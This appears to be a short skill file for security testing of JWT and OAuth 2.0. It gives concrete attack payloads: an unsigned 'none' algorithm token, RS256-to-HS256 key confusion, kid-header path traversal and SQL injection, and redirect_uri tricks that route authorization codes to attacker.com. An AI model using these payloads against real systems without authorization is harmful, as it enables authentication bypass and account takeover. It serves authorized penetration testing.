---
name: jwt_oauth_bypass
description: JWT vulnerability testing (none algorithm, key confusion, kid injection) and OAuth 2.0 flow bypasses
---

# JWT & OAuth 2.0 Security Testing

## 1. JWT "none" Algorithm
Decode token and modify header:
```json
{
  "alg": "none",
  "typ": "JWT"
}
```
Remove signature part (keep final period `header.payload.`). Try variations: `None`, `NONE`, `nOnE`.

## 2. Key Confusion (RS256 to HS256)
If server verifies RS256 token using public key, modify header to `"alg": "HS256"` and sign token using the server's public key as HMAC secret.

## 3. Key ID (kid) Header Injection
- **Path traversal to known file**:
  ```json
  {"alg": "HS256", "typ": "JWT", "kid": "../../../dev/null"}
  ```
  Sign token with empty string `""`.
- **SQL Injection in kid**:
  ```json
  {"alg": "HS256", "typ": "JWT", "kid": "key1' UNION SELECT 'my_secret'--"}
  ```

## 4. OAuth Redirect URI Manipulation
- Parameter pollution: `?redirect_uri=https://target.com&redirect_uri=https://attacker.com`
- Subdomain / Path bypass: `https://target.com.attacker.com` or `https://target.com/callback/../../attacker`
- Open redirect chaining: redirect to an unvalidated open redirect on target that forwards code/token to attacker.
